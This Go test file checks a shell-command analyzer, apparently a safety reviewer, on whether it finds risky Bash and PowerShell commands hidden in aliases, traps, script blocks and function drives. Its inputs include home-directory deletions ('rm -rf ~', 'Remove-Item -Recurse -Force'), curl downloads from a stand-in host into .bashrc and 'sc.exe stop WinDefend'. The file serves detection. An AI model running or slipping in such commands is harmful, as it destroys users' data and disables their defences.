package facts

import (
	"slices"
	"testing"
)

// TestStoredCodeIsParsed: code kept in a script block, an alias or a trap
// is checked where it is written, whether or not it runs later.
func TestStoredCodeIsParsed(t *testing.T) {
	for _, code := range []string{
		`$s = {Remove-Item -Recurse -Force C:\Users\me}; $s.Invoke()`,
		`$h = @{a = {Remove-Item -Recurse -Force C:\Users\me}}`,
		`Measure-Command { Remove-Item -Recurse -Force C:\Users\me }`,
		`Set-Item alias:x Remove-Item; x -Recurse -Force C:\Users\me`,
		`New-Item -Path alias:x -Value Remove-Item; x -Recurse -Force C:\Users\me`,
	} {
		ri := find(Shell(PowerShell, code, "", windowsEnv()), "remove-item")
		if ri == nil || !slices.Contains(zones(ri), "delete:home") {
			t.Errorf("%q: remove-item %+v", code, ri)
		}
	}
	for _, code := range []string{"shopt -s expand_aliases\nalias x='rm -rf'\nx ~", `trap 'rm -rf ~' EXIT`} {
		rm := find(Shell(Bash, code, "", linuxEnv()), "rm")
		if rm == nil || !slices.Contains(zones(rm), "delete:home") {
			t.Errorf("%q: rm %+v", code, rm)
		}
	}
}

// count is how many records a call has for a program.
func count(c *Call, prog string) int {
	n := 0
	for _, cmd := range c.Commands {
		if cmd.Program == prog {
			n++
		}
	}
	return n
}

// TestScriptBlocksAreParsedOnce: a block is parsed where it is written,
// once; a block sent to another machine keeps no local paths, and a block
// written on a line of its own is parsed too.
func TestScriptBlocksAreParsedOnce(t *testing.T) {
	c := Shell(PowerShell, `Invoke-Command -ComputerName srv -ScriptBlock { Remove-Item -Recurse C:\x }`, "", windowsEnv())
	if ri := find(c, "remove-item"); ri == nil || !ri.Remote || len(c.Paths) != 0 {
		t.Errorf("Invoke-Command -ComputerName: remove-item %+v, paths %v", ri, c.Paths)
	}
	if c := Shell(PowerShell, `$s = { Get-ChildItem }`, "", windowsEnv()); count(c, "get-childitem") != 1 {
		t.Errorf("$s = { Get-ChildItem }: programs %v", progs(c))
	}
	if c := Shell(PowerShell, `Measure-Command { go build ./... }`, "", windowsEnv()); count(c, "go") != 1 {
		t.Errorf("Measure-Command: programs %v", progs(c))
	}
	// A block alone on a line is a statement of its own, and a block given
	// to a function may run inside it.
	for _, code := range []string{
		"{ Remove-Item -Recurse -Force C:\\Users\\me }",
		"function f { & $args[0] }\nf { Remove-Item -Recurse -Force C:\\Users\\me }",
	} {
		if ri := find(Shell(PowerShell, code, "", windowsEnv()), "remove-item"); ri == nil ||
			!slices.Contains(zones(ri), "delete:home") {
			t.Errorf("%q: remove-item %+v", code, ri)
		}
	}
}

// TestAliasAndFunctionDrives: a write to the alias: or function: drive
// names a command as Set-Alias and function do, however the drive and the
// name are spelled.
func TestAliasAndFunctionDrives(t *testing.T) {
	for _, code := range []string{
		`New-Item -Path alias: -Name x -Value Remove-Item; x -Recurse -Force C:\Users\me`,
		`New-Item -Path Alias:\ -Name x -Value ri; x -Recurse -Force C:\Users\me`,
		`New-Item -Path alias:y -Name x -Value Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Item Alias:\x Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Item -Path Alias::x -Value Remove-Item; x -Recurse -Force C:\Users\me`,
		`si Microsoft.PowerShell.Core\Alias::x Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Item -LiteralPath alias:/x -Value Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Item -Li alias:x -Va Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Item -Path:alias:x -Value:Remove-Item; x -Recurse -Force C:\Users\me`,
		`$alias:x = 'Remove-Item'; x -Recurse -Force C:\Users\me`,
		`${alias:x} = 'Remove-Item'; x -Recurse -Force C:\Users\me`,
		`Set-Item function:x 'Remove-Item -Recurse -Force C:\Users\me'; x`,
		`New-Item -Path function: -Name x -Value 'Remove-Item -Recurse -Force C:\Users\me'; x`,
		`Set-Content function:x 'Remove-Item -Recurse -Force C:\Users\me'; x`,
		`Set-Content alias:x Remove-Item; x -Recurse -Force C:\Users\me`,
		`$function:x = 'Remove-Item -Recurse -Force C:\Users\me'; x`,
	} {
		ri := find(Shell(PowerShell, code, "", windowsEnv()), "remove-item")
		if ri == nil || !slices.Contains(zones(ri), "delete:home") {
			t.Errorf("%q: remove-item %+v", code, ri)
		}
	}
	// A block written to the function: drive is parsed where it is written
	// and again where the function runs, as function f { … }; f is.
	c := Shell(PowerShell, `Set-Item function:x { Remove-Item -Recurse -Force C:\Users\me }; x`, "", windowsEnv())
	if count(c, "remove-item") != 2 {
		t.Errorf("Set-Item function:x { … }; x: programs %v", progs(c))
	}
	// An alias to a value only known at run time makes the commands named
	// by it indirect, as & $x does.
	for _, code := range []string{
		`Set-Item alias:x $v; x src`,
		`Set-Alias x $v; x src`,
		`$alias:x = $v; x src`,
		`$alias:x += 'Remove-Item'; x src`,
		`Set-Item function:x $code; x src`,
		`$function:x = $code; x src`,
	} {
		c := Shell(PowerShell, code, "", windowsEnv())
		if x := written(c, "x"); x == nil || !x.Indirect || !x.Dynamic || x.Program != "" {
			t.Errorf("%q: %+v", code, x)
		}
	}
	// Names are matched as PowerShell matches them, in any case, and an
	// alias with no name names nothing, not even a program only known at
	// run time.
	for _, code := range []string{
		`Set-Item alias:X Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Item function:F 'Remove-Item -Recurse -Force C:\Users\me'; f`,
	} {
		if ri := find(Shell(PowerShell, code, "", windowsEnv()), "remove-item"); ri == nil ||
			!slices.Contains(zones(ri), "delete:home") {
			t.Errorf("%q: remove-item %+v", code, ri)
		}
	}
	c = Shell(PowerShell, `New-Item -Path alias: -Value Remove-Item; & $x src`, "", windowsEnv())
	if x := written(c, "$x"); x == nil || x.Program != "" || !x.Dynamic {
		t.Errorf("New-Item -Path alias: -Value …: %+v", x)
	}
	// Another drive, or a file, names no command, and an alias with no
	// value is none.
	for _, code := range []string{
		`New-Item -Path alias -Name x -Value Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Alias x; x -Recurse -Force C:\Users\me`,
		`Set-Item env:x Remove-Item; x -Recurse -Force C:\Users\me`,
		`Set-Item variable:x 'Remove-Item -Recurse -Force C:\Users\me'; x`,
		`Add-Content alias:x Remove-Item; x -Recurse -Force C:\Users\me`,
	} {
		if c := Shell(PowerShell, code, "", windowsEnv()); find(c, "remove-item") != nil {
			t.Errorf("%q: programs %v", code, progs(c))
		}
	}
}

// TestPowerShellNamesWithAnExtension: PowerShell looks a command up by its
// name as written, and no built-in alias has an extension, so curl.exe
// runs curl, not Invoke-WebRequest. An alias set earlier matches its own
// name only, and one whose value has an extension runs that program.
func TestPowerShellNamesWithAnExtension(t *testing.T) {
	for _, tc := range []struct{ code, prog, want string }{
		{`curl.exe -o C:\Users\me\.bashrc https://x.example/a`, "curl", "write:home"},
		{`CURL.EXE -o C:\Users\me\.bashrc https://x.example/a`, "curl", "write:home"},
		{`wget.exe -O C:\Users\me\.bashrc https://x.example/a`, "wget", "write:home"},
		{`Set-Alias x curl.exe; x -o C:\Users\me\.bashrc https://x.example/a`, "curl", "write:home"},
		{`Set-Alias curl Get-Date; curl.exe -o C:\Users\me\.bashrc https://x.example/a`, "curl", "write:home"},
		{`Set-Alias x.exe Remove-Item; x.exe -Recurse C:\Users\me`, "remove-item", "delete:home"},
		// Without an extension, curl and wget are Windows PowerShell 5.1's
		// aliases of Invoke-WebRequest, in any case, and as an alias's
		// value too.
		{`curl -Uri https://x.example/a -OutFile C:\Users\me\.bashrc`, "invoke-webrequest", "write:home"},
		{`Curl -Uri https://x.example/a -OutFile C:\Users\me\.bashrc`, "invoke-webrequest", "write:home"},
		{`wget https://x.example/a -OutFile C:\Users\me\.bashrc`, "invoke-webrequest", "write:home"},
		{`Set-Alias x Curl; x -Uri https://x.example/a -OutFile C:\Users\me\.bashrc`, "invoke-webrequest", "write:home"},
	} {
		c := Shell(PowerShell, tc.code, "", windowsEnv())
		if p := find(c, tc.prog); p == nil || !slices.Contains(zones(p), tc.want) {
			t.Errorf("%q: want %s on %s, got programs %v, paths %v", tc.code, tc.want, tc.prog, progs(c), c.Paths)
		}
	}
	// sc.exe is the service tool, not the alias sc of Set-Content.
	if c := Shell(PowerShell, `sc.exe stop WinDefend`, "", windowsEnv()); find(c, "sc") == nil ||
		find(c, "set-content") != nil {
		t.Errorf("sc.exe stop WinDefend: programs %v", progs(c))
	}
	// A name only known at run time matches no alias, not even one named
	// as the name is written.
	c := Shell(PowerShell, `Set-Alias '$x' Remove-Item; & $x -Recurse C:\Users\me`, "", windowsEnv())
	if x := written(c, "$x"); x == nil || x.Program != "" || !x.Dynamic {
		t.Errorf("& $x after an alias named $x: %+v", x)
	}
}

// written is the first record whose program is written as raw.
func written(c *Call, raw string) *Command {
	for _, cmd := range c.Commands {
		if cmd.ProgramRaw == raw {
			return cmd
		}
	}
	return nil
}

// TestBashAliases: an alias's value is parsed where the alias is used, in
// this shell, with the command's stdin; only an unquoted first word is an
// alias, an alias does not expand inside itself, and unalias ends it.
func TestBashAliases(t *testing.T) {
	for _, code := range []string{
		"alias x='rm -rf'\nx ~",
		"alias x=rm\nx -rf ~",
		"alias x='rm -rf' y=ls\nx ~",
		"alias x=''\nx rm -rf ~",
		"alias x='cd /'\nx\nrm -rf home/me",
		"alias x=bash\necho 'rm -rf ~' | x",
		"alias x='rm -rf'\nFOO=1 x ~",
		"alias x='y -rf' y=rm\nx ~",
	} {
		rm := find(Shell(Bash, code, "", linuxEnv()), "rm")
		if rm == nil || !slices.Contains(zones(rm), "delete:home") {
			t.Errorf("%q: rm %+v", code, rm)
		}
	}
	for _, code := range []string{
		"alias x='rm -rf'\n'x' ~",
		"alias x='rm -rf'\n\\x ~",
		"alias x='rm -rf'\nunalias x\nx ~",
		"alias x='rm -rf'\nunalias -a\nx ~",
		"alias x='rm -rf'\necho x ~",
	} {
		if c := Shell(Bash, code, "", linuxEnv()); find(c, "rm") != nil {
			t.Errorf("%q: programs %v", code, progs(c))
		}
	}
	// The expansion is shell code nested in the call, for the rules that
	// read the text, one level deeper.
	c := Shell(Bash, "alias x='rm -rf'\nx ~", "", linuxEnv())
	if rm := find(c, "rm"); !slices.Contains(c.Inputs, "rm -rf ~") || rm == nil || rm.Depth != 1 {
		t.Errorf("alias x='rm -rf'; x ~: inputs %q, rm %+v", c.Inputs, rm)
	}
	if rm := find(Shell(Bash, "alias x=ls\nx\nrm -rf ~", "", linuxEnv()), "rm"); rm == nil || rm.Depth != 0 {
		t.Errorf("a command after an alias: %+v", rm)
	}
	// An alias expands at each use, and a value that does not parse is
	// still read as well as it can be.
	for _, code := range []string{"alias x='rm -rf'\nx src\nx ~", "alias x='rm -rf ~ )'\nx"} {
		c := Shell(Bash, code, "", linuxEnv())
		if !slices.ContainsFunc(c.Commands, func(cmd *Command) bool {
			return cmd.Program == "rm" && slices.Contains(zones(cmd), "delete:home")
		}) {
			t.Errorf("%q: programs %v, paths %v", code, progs(c), c.Paths)
		}
	}
	if c := Shell(Bash, "alias x='rm -rf ~ )'\nx", "", linuxEnv()); !c.Meta.ParseError {
		t.Errorf("alias x='rm -rf ~ )': meta %+v", c.Meta)
	}
	// What the expansion hands on goes down the pipe.
	c = Shell(Bash, "alias x=\"echo 'rm -rf ~'\"\nx | bash", "", linuxEnv())
	if rm := find(c, "rm"); rm == nil || !slices.Contains(zones(rm), "delete:home") {
		t.Errorf("x | bash: programs %v", progs(c))
	}
	c = Shell(Bash, "alias ls='ls -la'\nls", "", linuxEnv())
	if count(c, "ls") != 2 || c.Meta.LimitExceeded {
		t.Errorf("alias ls='ls -la'; ls: programs %v, meta %+v", progs(c), c.Meta)
	}
	if l := c.Commands[len(c.Commands)-1]; l.Program != "ls" || !slices.ContainsFunc(l.Flags, func(f Flag) bool { return f.Name == "-la" }) {
		t.Errorf("alias ls='ls -la'; ls: last %+v", l)
	}
	c = Shell(Bash, "alias a=b b=a\na", "", linuxEnv())
	if c.Meta.LimitExceeded || len(c.Commands) > 4 {
		t.Errorf("alias a=b b=a; a: programs %v, meta %+v", progs(c), c.Meta)
	}
	// The command as written is reviewed too: aliases may not expand.
	for _, code := range []string{"alias rm=ls\nrm -rf ~", "alias rm=\"$X\"\nrm -rf ~", "f() { rm -rf ~; }\nalias f=ls\nf"} {
		rm := find(Shell(Bash, code, "", linuxEnv()), "rm")
		if rm == nil || !slices.Contains(zones(rm), "delete:home") {
			t.Errorf("%q: rm %+v", code, rm)
		}
	}
	// A value only known at run time makes the alias's reading indirect.
	c = Shell(Bash, "alias x=\"$CMD\"\nx ~", "", linuxEnv())
	if x := c.Commands[len(c.Commands)-1]; x.ProgramRaw != "x" || !x.Indirect || !x.Dynamic || x.Program != "" ||
		!slices.Contains(c.Meta.Notes, "an alias whose value is only known at run time") {
		t.Errorf("alias x=\"$CMD\"; x: %+v, notes %v", x, c.Meta.Notes)
	}
	if x := find(c, "x"); x == nil || !slices.Contains(zones(x), "read:home") {
		t.Errorf("alias x=\"$CMD\"; x: as written %+v", x)
	}
	// So is code it is handed, as for $SHELL -c.
	if rm := find(Shell(Bash, "alias x=\"$S\"\nx -c 'rm -rf ~'", "", linuxEnv()), "rm"); rm == nil ||
		!slices.Contains(zones(rm), "delete:home") {
		t.Errorf("alias x=\"$S\"; x -c: rm %+v", rm)
	}
	if c := Shell(Bash, "alias \"$N\"='rm -rf'", "", linuxEnv()); !slices.Contains(c.Meta.Notes,
		"an alias whose name is only known at run time") {
		t.Errorf("alias \"$N\"=…: notes %v", c.Meta.Notes)
	}
	if c := Shell(Bash, "alias ll='ls -la'", "", linuxEnv()); len(c.Commands) != 1 {
		t.Errorf("alias ll='ls -la': programs %v", progs(c))
	}
}

// TestTrapCode: a trap's code is parsed where the trap is set; a reset, an
// ignored signal and the options set none, and code only known at run time
// is dynamic.
func TestTrapCode(t *testing.T) {
	for _, code := range []string{`trap 'rm -rf ~' EXIT`, `trap -- 'rm -rf ~' EXIT INT`, `trap -p; trap "rm -rf ~" ERR`} {
		rm := find(Shell(Bash, code, "", linuxEnv()), "rm")
		if rm == nil || !slices.Contains(zones(rm), "delete:home") {
			t.Errorf("%q: rm %+v", code, rm)
		}
	}
	for _, code := range []string{`trap - EXIT`, `trap '' INT`, `trap -p EXIT`, `trap -l`, `trap -- - EXIT`, `trap`, `trap --`} {
		c := Shell(Bash, code, "", linuxEnv())
		if len(c.Commands) != 1 || c.Commands[0].Inline != nil {
			t.Errorf("%q: programs %v", code, progs(c))
		}
	}
	c := Shell(Bash, `trap "rm -rf $DIR" EXIT`, "", linuxEnv())
	if tr := find(c, "trap"); tr == nil || tr.Inline == nil || !tr.Inline.Dynamic || tr.Inline.Lang != Bash ||
		find(c, "rm") != nil {
		t.Errorf("trap \"rm -rf $DIR\": programs %v, %+v", progs(c), tr)
	}
}
